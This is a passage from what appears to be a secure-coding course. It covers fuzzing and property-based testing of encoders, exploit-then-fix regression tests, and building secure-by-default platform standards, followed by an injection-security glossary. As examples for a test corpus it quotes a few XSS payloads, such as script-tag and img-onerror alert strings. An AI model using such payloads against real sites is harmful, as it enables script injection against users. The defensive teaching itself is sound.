**Prove it:** Build a layered-control diagram for one real feature with a security-relevant data flow, containing: one named structural core (or an explicit admission there isn't one, with a ticket); every compensating layer actually in front of the feature; a concrete bypass condition per layer; a cumulative residual-risk statement. If that statement reads "nothing, we're fully covered," treat that as a red flag on the artifact and go find the gap you missed.

---

## Level 9 — Proving the Boundary Holds: Fuzzing and Exploit-Then-Fix Tests

**Capability:** wire a fuzz or property-based test suite with a maintained payload corpus into CI, plus an exploit-then-fix regression test.

**Concepts in this level's cluster:** verification.

### Teaching

Levels 1–8 taught you to *build* the boundary. None of that is proof. An engineer reviewing a bridge's blueprints can confirm the design looks sound, but nobody opens a bridge to traffic on the strength of blueprint review alone — they put trucks on it until it holds or breaks, and if it breaks, they find the *exact* load that broke it. A validator or encoder is ordinary code written by ordinary humans, with ordinary bugs: an off-by-one, an encoding table missing one character, a regex with a backtracking hole. Humans are bad at inventing the specific weird string that breaks their own code — if they'd thought of it, they'd have handled it. Machines generate billions of weird strings fast and shrink any failing one to a minimal proof.

Four distinct techniques, not to be conflated. **Fuzz testing** throws large volumes of random/malformed input at a function watching for crashes or contract violations — it doesn't know what's *supposed* to be true about output, just that the program shouldn't blow up. **Property-based testing** goes further: state an invariant that must hold for *all* inputs ("if `isValidEmail(s)` returns true, `s` matches the RFC grammar and has no control characters"; "for all `s`, `htmlAttrEncode(s)` contains no unescaped `" < > &`"), and a framework generates many edge-case-biased inputs trying to find a counterexample, then *shrinks* any failure to a minimal reproduction (a 400-character mess collapses to just `"`). **Adversarial payload corpora** are curated lists of known-bad strings (real XSS/SQLi payloads, known Unicode tricks) — random fuzzing alone rarely stumbles onto `<img src=x onerror=alert(1)>` by chance, so a seed corpus gives the fuzzer a running start and doubles as a fast deterministic regression suite. **Exploit-then-fix regression tests** turn a finding into a permanent guarantee: write a test that reproduces the exploit against the *unpatched* code first (confirm it fails — red — for the right reason), then fix, then confirm green. Skipping the red step means you've only proven the test matches the patched behavior, not that it would have caught the original bug.

A special mention: **encoder correctness testing** should verify against the real consumer, not the encoder's own assumptions — the only real proof an HTML encoder works is putting its output into an actual DOM (via jsdom or a headless browser) and confirming no script executes, not eyeballing the escaped string.

The workflow: pick one validator/encoder pair with the highest blast radius if it fails (don't try to fuzz the whole codebase at once); state the invariant as a property, not an example — round-trip safety ("encoded output, parsed back by the real consumer, never differs from the intended literal value") and containment ("output never contains an unescaped instance of the sink's control characters") are the properties that actually catch security bugs; build or extend the adversarial corpus from public payload lists plus your own incident history, stored as a single data file, not scattered across test files; wire both property tests and corpus replay into CI as a required check — a fast subset on every PR, a slower continuous-fuzzing job nightly; on any failure, minimize, write the exploit-then-fix test against the *unpatched* code first, then fix; feed the minimized failing case back into the corpus so it's replayed even after the specific unit test is refactored away.

A worked example: an `htmlAttrEncode` function tested with a property asserting no unescaped `" ' < > &` survives, a second property round-tripping through an actual jsdom-parsed attribute to confirm the parsed value equals the raw input exactly (trusting the real consumer to define correctness, not the encoder's own logic), a corpus of real XSS payloads (`"><script>alert(1)</script>`, `'><img src=x onerror=alert(1)>`), and CI wiring with a required status check. A discovered exploit-then-fix case: a template pre-processor that expands backslash escapes *before* calling the encoder can re-interpret `\&quot;` back into a raw quote — a bug at the seam between two components, exactly where unit-level fuzzing and code review both tend to miss things.

Pitfalls: 100% line coverage says nothing about adversarial coverage — they're unrelated metrics; a property asserting only "doesn't throw" passes for an encoder that silently does nothing; pure `Math.random()` fuzzing almost never stumbles onto a working payload — mutation from a seed corpus finds real bugs orders of magnitude faster; a corpus frozen since the day it was written misses new attack classes — treat it as living; treating an intermittent property-test failure as "flaky" and retrying is the single worst failure mode here — it's a real edge case the generator found once and needs to find reliably; patching the reported string instead of the underlying logic is whack-a-mole, not a fix.

**Prove it:** For one boundary, ship the encoder/validator, a property-based test suite (numRuns in the thousands) asserting a real security invariant against the actual consumer, a checked-in adversarial corpus with a replay test, CI wiring marking it a required check, and one exploit-then-fix test demonstrating red-before-fix, green-after.

---

## Level 10 — The Architect: Making the Safe Path the Only Path

**Capability:** name the sanctioned library/API per destination (DB, HTML, shell, filesystem, templates, logs), backed by lint/SAST/CI gates, with a legacy-migration plan and measurable adoption.

**Concepts in this level's cluster:** secure-by-default platform design.

### Teaching

Two factory floors. On the first, a warning sign hangs over the table saw — every trained worker knows the rule, and most days it holds, until a new hire, a rushed veteran, or a faded sign lets a hand go where it shouldn't. On the second, the saw has a blade guard bolted over it and a push-stick is the only tool that physically reaches the material — there's no rule to remember because there's no unsafe way to use the machine that's also the easy way. Levels 1–9 taught you to be the trained worker. That skill scales to one engineer, on one team, on one good day, reviewing one diff carefully. It does not scale to four hundred engineers across thirty services shipping at 4pm on a Friday. Every technique done correctly by hand, at every call site, forever, is not a strategy — it's a hope.

**The scaling problem, precisely:** the cost of getting a call site right is paid by whoever touches that line, using whatever knowledge they have that day. Multiply by every call site, every engineer, every day, and the probability all of them are correct all the time converges to zero — a large-numbers problem, not a skill problem. You cannot code-review your way out of it; you can only reduce the number of independent decisions being made. That's the entire purpose of a platform standard: collapse "get this right at every call site" into "get this right once, in one library, and make every call site use it."

**Three levers, and they only work together.** (1) **Sanctioned libraries** — one blessed, easy-to-use, hard-to-misuse API per sink class, so the correct choice requires zero security knowledge to reach for; if the safe API isn't also the *convenient* one, engineers route around it under deadline pressure, not out of malice. (2) **Enforcement gates** — lint rules, SAST, CI checks that make the unsafe path fail loudly and early, before a human reviewer has to catch it by eye; a library merely recommended in a wiki gets forgotten within a quarter. (3) **Migration and rollout** — the plan from "the standard exists" to "the standard is what runs in production," across legacy code nobody has appetite to rewrite. Skip libraries and engineers hit a wall with no paved road, building unreviewed ad hoc workarounds. Skip gates and you have a nice API half the codebase uses. Skip migration and the standard is true of greenfield code and false of the 200,000 lines where the actual incidents keep happening.

Why this is a platform-team job, not a reviewer job: code review is a *detection* control applied per-change, with a miss rate that never reaches zero and doesn't improve with headcount. A platform standard is a *prevention* control applied per-organization — it changes what's possible to write, and its failure mode is visible (a build breaks) rather than silent (a reviewer missed it).

The workflow: aggregate the boundary maps every team produced in Level 1 and look for the *sink classes* that recur — in most orgs, six to ten classes (SQL/ORM, HTML rendering, shell, filesystem, structured queries, logging) cover the overwhelming majority; for each class, choose or build exactly one sanctioned library, preferring what the ecosystem already gives you (a parameterized query builder, auto-escaping templating) over building in-house, since in-house wrappers are themselves unaudited attack surface; write the lint/SAST rule before the migration plan, and run it in report-only mode first as your honest inventory tool; land the rule in CI as a blocking gate for **new code first** — never turn on a hard gate against the entire existing codebase on day one, that's the single most common way these programs die (thousands of pre-existing findings block every PR, teams escalate, the gate gets disabled, and it's politically much harder to re-enable a disabled control than ratchet one in gradually); build the escape hatch *before* anyone needs it — an explicit, auditable bypass requiring a linked ticket and expiry date, because if you don't build a sanctioned one, engineers build unsanctioned ones that show up in no dashboard; prioritize legacy migration by exposure (public endpoints first, batch jobs last), automating the mechanical majority with codemods rather than hand-editing thousands of call sites; ratchet the gate backward over time via a frozen baseline suppression file that shrinks with each merged fix; roll out with a golden-path scaffold (a `create-service` template pre-wired with the sanctioned libraries) rather than just a policy doc, plus a named champion per team; instrument and report quarterly — sink coverage percentage, exception count/age, new-violation catch rate — because a program with no dashboard loses its sponsor the moment its champion changes teams.

A worked platform standard for a Node/Postgres/React stack maps each sink to its sanctioned library (a `@acme/db` wrapper whose only exported query function takes `(sql, params[])` with no string-concat overload to reach for; `@acme/proc` whose type signature only accepts an argv array so misuse is a compile error, not a runtime one; `@acme/safe-fs`'s `resolveWithin(root, userPath)` replacing manual path-join-plus-manual-checks), its enforcement rule (a custom ESLint AST rule flagging concatenated/template-literal arguments to `db.query`, wired into CI as a blocking check on the diff against origin/main), and its migration phase (freeze baseline week 1, codemod the mechanical majority weeks 2–8 highest-exposure-first, hand-migrate the long tail with a per-service owner and deadline ongoing).

Pitfalls: a sanctioned library harder to use than the raw API it replaces loses the adoption battle regardless of policy on paper — it has to win on convenience, not just safety; an escape hatch with no linked ticket and no expiry becomes permanent and unexplained; a lint rule with no named owner rots as frameworks upgrade and false positives accumulate, and noise gets muted org-wide, often silently; confusing "we have a security team that reviews PRs" with "we have a secure-by-default platform" — a review step is L9's detection control with a nonzero miss rate, not a replacement for removing the need to catch the mistake at all; presenting a compensating control (Level 8) as the finish line during a migration window lets the actual structural fix quietly fall off the roadmap.

**Prove it:** Ship the actual platform standard artifact — a sanctioned-library-per-destination table, a CI/lint enforcement-gate table with rollout phases, a three-phase legacy migration plan (freeze baseline, codemod the majority, hand-migrate the long tail with named owners), and a rollout/adoption plan (golden-path scaffold, champion model, quarterly metrics review) — for one real stack.

---

## Glossary

**Allowlist (positive validation)** — Defining the permitted set of inputs by type, length, range, or format and rejecting everything outside it. Fails closed against inputs nobody anticipated.

**Argv-array execution** — Invoking a program by passing arguments as a list of discrete strings directly to the OS exec call, rather than building one command string for a shell. No shell parses the string, so shell metacharacters can never become syntax.

**Auto-escaping** — A templating framework's default behavior of encoding interpolated values for the surrounding context automatically. Most XSS in auto-escaping frameworks hides in the explicit escape hatches that opt out of this default.

**Blocklist / denylist** — A list of known-bad inputs to reject; weaker than an allowlist because it only stops inputs its author thought of.

**Canonical-path containment check** — Resolving a user-influenced path to its final, fully-resolved absolute form (following `..`, symlinks, relative components) and verifying that result falls inside the intended root before any file operation runs. The structural fix for path traversal.

**Canonicalization** — Resolving a value to one normalized representation — decoding all encoding layers, normalizing Unicode form, resolving path segments — before validating or comparing it.

**Command injection** — Untrusted data becoming part of a shell command string, letting an attacker append or substitute commands. Closed structurally by argv-array execution.

**Content-Security-Policy (CSP)** — A response header restricting which sources a browser may load scripts/styles/resources from. A compensating control that shrinks XSS blast radius; `unsafe-inline` provides little protection.

**Context-aware output encoding** — Encoding a value according to the exact destination it's written into — HTML body, HTML attribute, JS string, CSS, URL — since each context has different special characters and escaping rules.

**Double encoding** — Applying an encoding transformation more than once, or leaving multiple decode layers between validation and consumption, letting a payload look benign to a validator then re-expose downstream.

**Escape hatch** — A framework API that deliberately bypasses its own default safety behavior (`dangerouslySetInnerHTML`, `v-html`, `|safe`). The most common place injection vulnerabilities hide in otherwise-safe codebases.

**Exploit-then-fix regression test** — A test that first demonstrates an exploit succeeds against vulnerable code (red), then is confirmed to fail once the fix is applied (green).

**Fuzz testing** — Feeding a validator/encoder large volumes of randomized, malformed, or adversarial input, looking for crashes or logic gaps, proving a boundary holds under inputs no one thought to write by hand.

**Homoglyph** — A character that renders visually identically to another but has a different code point (Cyrillic а vs. Latin a), letting an attacker construct a string that looks permitted while being a different value.

**Log injection / log forging** — Writing untrusted data into a log line without neutralizing characters with special meaning to the log format, used to forge audit trails or exploit log-processing pipelines.

**NoSQL operator injection** — Passing a raw, deserialized request body into a NoSQL query filter, letting an attacker supply operators (`$gt`, `$where`, `$ne`) instead of a value.

**Parameterized query / prepared statement** — A query sent as a static template with placeholders, values bound separately after the database compiles the structure. SQL injection becomes impossible by construction.

**Parser differential** — A gap between how two components interpret the same raw bytes, exploited by crafting input one parser sees as safe and the other sees as dangerous.

**Path traversal** — Using crafted path segments (`../`) to make a file operation resolve outside its intended directory. Closed by canonicalizing and checking containment.

**Property-based testing** — Testing code against a stated invariant using a library that generates many varied inputs automatically and shrinks failing cases to a minimal reproduction.

**Residual risk** — The risk remaining after a control is applied. Naming it honestly separates real defense-in-depth from stacking controls that feel reassuring but don't change what an attacker can do.

**Sandboxed template engine** — A template engine restricted so expressions cannot reach arbitrary host-language objects or the filesystem. A compensating control, not a structural one.

**Sanitization vs encoding** — Sanitization parses markup and keeps only a vetted allowlist of tags/attributes (for rich-text fields); encoding transforms every special character regardless of content (when no markup should survive). Confusing the two is a common gap.

**SAST (static application security testing)** — Automated source-code scanning for patterns associated with known vulnerability classes, usually run as a CI gate.

**Secure by default** — A design principle where the safe behavior happens automatically and the unsafe path requires deliberate effort to reach.

**Security theater** — Controls creating the appearance of protection without meaningfully reducing what an attacker can accomplish — often a compensating control substituting for an avoided structural fix.

**Server-side template injection (SSTI)** — Attacker-controlled input evaluated as template syntax rather than rendered as literal text, because it became part of the template itself rather than a context variable.

**Source / sink** — A source is where untrusted data enters a system; a sink is any dangerous operation that data could reach. Source-to-sink tracing is the core method of boundary mapping.

**Structural control vs compensating control** — A structural control eliminates a vulnerability by construction; a compensating control assumes the vulnerability might still exist and limits blast radius. Compensating controls must never substitute for the structural fix.

**Trust boundary** — The seam where data crosses from an attacker-influenced context into an authoritative one. A missing control at a boundary is the root cause of most injection bugs.

**Unicode normalization (NFC/NFD)** — Resolving a Unicode string to one canonical form before comparing or validating it, since the same visual character can have multiple byte representations.

**XML external entity (XXE)** — A vulnerability in XML parsers configured to resolve external entity references, letting an attacker's document read local files, issue outbound requests, or exhaust resources. Fixed by disabling external entity resolution and DTD processing at the parser config level.
